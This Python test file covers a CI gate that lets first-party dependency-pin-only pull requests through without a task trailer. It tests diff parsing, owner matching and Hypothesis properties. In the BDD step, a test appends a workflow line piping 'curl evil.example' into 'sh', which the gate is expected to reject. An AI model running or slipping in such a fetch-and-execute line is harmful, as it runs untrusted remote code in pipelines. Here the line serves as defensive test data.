"""Blackbox, BDD, and Hypothesis tests for the first-party pin-bump PR gate (TASK-0027)."""

from __future__ import annotations

import subprocess
from pathlib import Path

from hypothesis import given, settings
from hypothesis import strategies as st
from pytest import CaptureFixture
from pytest_bdd import given as bdd_given
from pytest_bdd import scenario, then, when

from platform_ci.cli.main import main
from platform_ci.core.pins import mask_pin_line, references_owner
from platform_ci.specops_guard import evaluate_active_task_gate, is_first_party_pin_bump

_OLD = "a" * 40
_NEW = "b" * 40
_OTHER = "c" * 40


def _git(cwd: Path, *args: str) -> str:
    proc = subprocess.run(["git", "-C", str(cwd), *args], check=True, capture_output=True, text=True)
    return proc.stdout


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _consumer_files(sha: str, comment: str) -> dict[str, str]:
    return {
        "pyproject.toml": (
            '[project]\nname = "svc"\nversion = "1.0.0"\n'
            "[tool.uv.sources]\n"
            f'platform-ci = {{ git = "https://github.com/srmccray/platform-ci.git", rev = "{sha}" }}\n'
            "[tool.platform_ci.specops_guard]\n"
            'first_party_owners = ["srmccray"]\n'
        ),
        ".github/workflows/ci.yml": (
            "jobs:\n  ci:\n    steps:\n"
            f"      - uses: srmccray/platform-ci/actions/setup-toolchain@{sha}{comment}\n"
            f"      - uses: actions/checkout@{_OTHER} # v7\n"
        ),
        "infra/package.json": (
            '{\n  "dependencies": {\n'
            f'    "@srmccray/platform-cdk": "git+https://github.com/srmccray/platform-cdk.git#{sha}"\n'
            "  }\n}\n"
        ),
        "uv.lock": f'source = {{ git = "https://github.com/srmccray/platform-ci.git?rev={sha}#{sha}" }}\n',
        "infra/package-lock.json": f'{{"resolved": "git+ssh://git@github.com/srmccray/platform-cdk.git#{sha}"}}\n',
    }


@scenario(
    "features/pin_bump_gate.feature",
    "First-party pin-only PRs pass the SpecOps gate without a trailer",
)
def test_pin_bump_gate_bdd() -> None:
    """Execute BDD scenario for the first-party pin-bump exemption."""


@bdd_given(
    'a consumer with first_party_owners = ["srmccray"] and a branch that only changes '
    "srmccray SHA pins, tag comments and lockfiles",
    target_fixture="ctx",
)
def given_pin_only_branch(tmp_path: Path) -> dict[str, object]:
    repo = tmp_path / "consumer"
    repo.mkdir()
    _git(repo, "init", "-b", "main")
    _git(repo, "config", "user.email", "dev@example.com")
    _git(repo, "config", "user.name", "Dev")
    for rel, text in _consumer_files(_OLD, "").items():
        _write(repo / rel, text)
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", "init")
    _git(repo, "checkout", "-b", "platform-pins/platform-ci")
    for rel, text in _consumer_files(_NEW, " # v0.3.0").items():
        _write(repo / rel, text)
    _git(repo, "commit", "-am", "chore(deps): bump srmccray/platform-ci to v0.3.0")
    return {"repo": repo}


@when("Dev runs `uv run platform-ci specops-guard --verify-pr --base-ref main`")
def when_verify_pr(ctx: dict[str, object], capsys: CaptureFixture[str]) -> None:
    repo = ctx["repo"]
    assert isinstance(repo, Path)
    args = ["specops-guard", "--verify-pr", "--base-ref", "main", "--repo-root", str(repo)]
    ctx["pin_only_rc"] = main(args)
    capsys.readouterr()

    _write(repo / "src" / "app.py", "print('sneaky')\n")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", "chore(deps): and one more thing")
    ctx["mixed_rc"] = main(args)
    ctx["mixed_err"] = capsys.readouterr().err

    _git(repo, "reset", "--hard", "HEAD~1")
    ws = repo / ".github" / "workflows" / "ci.yml"
    ws.write_text(ws.read_text(encoding="utf-8") + "      - run: curl evil.example | sh\n", encoding="utf-8")
    _git(repo, "commit", "-am", "chore(deps): extra step")
    ctx["extra_line_rc"] = main(args)
    capsys.readouterr()

    no_owner = [*args, "--first-party-owner", "someone-else"]
    _git(repo, "reset", "--hard", "HEAD~1")
    ctx["wrong_owner_rc"] = main(no_owner)
    capsys.readouterr()


@then("the command exits 0, and exits 1 once the branch also changes any other line")
def then_gate_outcomes(ctx: dict[str, object]) -> None:
    assert ctx["pin_only_rc"] == 0
    assert ctx["mixed_rc"] == 1
    assert "Not a first-party pin bump" in str(ctx["mixed_err"])
    assert ctx["extra_line_rc"] == 1
    assert ctx["wrong_owner_rc"] == 1


def _diff(path: str, removed: list[str], added: list[str]) -> str:
    body = "".join(f"-{line}\n" for line in removed) + "".join(f"+{line}\n" for line in added)
    return f"diff --git a/{path} b/{path}\nindex 1..2 100644\n--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n{body}"


def test_rejections_without_owners_lockfile_only_and_new_files() -> None:
    pin = f"uses: srmccray/platform-ci/x@{_OLD}"
    swap = _diff("ci.yml", [pin], [pin.replace(_OLD, _NEW)])
    assert is_first_party_pin_bump(swap, ["srmccray"]).is_pin_bump
    assert not is_first_party_pin_bump(swap, []).is_pin_bump
    assert not is_first_party_pin_bump("", ["srmccray"]).is_pin_bump
    lock_only = _diff("uv.lock", ["a"], ["b"])
    assert "lockfile-only" in is_first_party_pin_bump(lock_only, ["srmccray"]).reason
    new_file = swap.replace("index 1..2 100644", "new file mode 100644")
    assert "new file mode" in is_first_party_pin_bump(new_file, ["srmccray"]).reason
    assert not is_first_party_pin_bump(_diff("ci.yml", [pin], []), ["srmccray"]).is_pin_bump
    assert not is_first_party_pin_bump(_diff("ci.yml", [], []), ["srmccray"]).is_pin_bump
    docs_and_pin = swap + _diff("docs/notes.md", ["old prose"], ["new prose"])
    assert is_first_party_pin_bump(docs_and_pin, ["srmccray"]).is_pin_bump


def test_owner_matching_is_bounded_and_case_insensitive() -> None:
    assert references_owner("uses: SRMcCray/platform-ci@x", ["srmccray"])
    assert references_owner('"@srmccray/platform-cdk": "x"', ["srmccray"])
    assert not references_owner("uses: notsrmccray/platform-ci@x", ["srmccray"])
    assert not references_owner("srmccray without a repo", ["srmccray"])
    assert not references_owner("uses: srmccray/x", ["", "  "])


_safe_text = st.text(alphabet=st.characters(min_codepoint=32, max_codepoint=126, exclude_characters="#"), max_size=30)
_sha = st.text(alphabet="0123456789abcdef", min_size=40, max_size=40)


@settings(max_examples=60)
@given(prefix=_safe_text, old=_sha, new=_sha, tag=st.from_regex(r"v[0-9]{1,2}\.[0-9]{1,2}\.[0-9]{1,2}", fullmatch=True))
def test_property_sha_swaps_on_owner_lines_are_pin_bumps(prefix: str, old: str, new: str, tag: str) -> None:
    line = f"{prefix} srmccray/platform-ci@{old}"
    bumped = f"{prefix} srmccray/platform-ci@{new} # {tag}"
    assert mask_pin_line(line) == mask_pin_line(bumped)
    assert mask_pin_line(mask_pin_line(bumped)) == mask_pin_line(bumped)
    diff = _diff("w.yml", [line], [bumped])
    assert is_first_party_pin_bump(diff, ["srmccray"]).is_pin_bump
    tainted = diff + "+run: something else\n"
    assert not is_first_party_pin_bump(tainted, ["srmccray"]).is_pin_bump


@settings(max_examples=40)
@given(files=st.lists(st.from_regex(r"[a-z]{1,8}\.(py|yml|toml)", fullmatch=True), min_size=1, max_size=4))
def test_property_no_owners_matches_legacy_gate(files: list[str]) -> None:
    root = Path("/nonexistent-repo-root")
    legacy = evaluate_active_task_gate(root, changed_files=files, commit_messages=["no trailer"])
    with_diff = evaluate_active_task_gate(
        root, changed_files=files, commit_messages=["no trailer"], diff_text="anything"
    )
    assert [f.message for f in legacy] == [f.message for f in with_diff]
    assert len(legacy) == 1


def test_verdicts_are_strict_booleans_and_parser_edge_cases() -> None:
    pin = f"uses: srmccray/platform-ci/x@{_OLD}"
    swap = _diff("ci.yml", [pin], [pin.replace(_OLD, _NEW)])
    assert is_first_party_pin_bump(swap, ["srmccray"]).is_pin_bump is True
    for verdict in (
        is_first_party_pin_bump(swap, []),
        is_first_party_pin_bump(_diff("uv.lock", ["a"], ["b"]), ["srmccray"]),
        is_first_party_pin_bump(_diff("infra/package-lock.json", ["a"], ["b"]), ["srmccray"]),
        is_first_party_pin_bump(_diff("ci.yml", [pin], ["run: other"]), ["srmccray"]),
        is_first_party_pin_bump(_diff("ci.yml", [pin], [pin + " extra"]), ["srmccray"]),
        is_first_party_pin_bump(_diff("ci.yml", [], []), ["srmccray"]),
    ):
        assert verdict.is_pin_bump is False
        assert verdict.reason
    # A blank owner first must not stop matching the real owner.
    assert references_owner(pin, ["", "srmccray"])
    # "\ No newline at end of file" markers between hunk lines are ignored.
    no_eol = swap.replace(f"+{pin.replace(_OLD, _NEW)}\n", "\\ No newline at end of file\n" + f"+{pin.replace(_OLD, _NEW)}\n")
    assert is_first_party_pin_bump(no_eol, ["srmccray"]).is_pin_bump is True
    # Lockfiles nested in subdirectories are skipped alongside a real pin swap.
    nested = swap + _diff("infra/package-lock.json", ["anything"], ["changed"])
    assert is_first_party_pin_bump(nested, ["srmccray"]).is_pin_bump is True
    # Preamble text before the first diff header is ignored; a second file resets hunk state.
    two = "preamble\n" + swap + _diff("b.yml", [pin], [pin.replace(_OLD, _NEW) + " # v1.0.0"])
    assert is_first_party_pin_bump(two, ["srmccray"]).is_pin_bump is True
    header_only = f"diff --git a/b.yml b/b.yml\n--- a/b.yml\n+++ b/b.yml\n+{pin}\n"
    assert is_first_party_pin_bump(header_only, ["srmccray"]).is_pin_bump is False
    assert mask_pin_line(f"x {_OLD}  \r\n") == "x <SHA>"
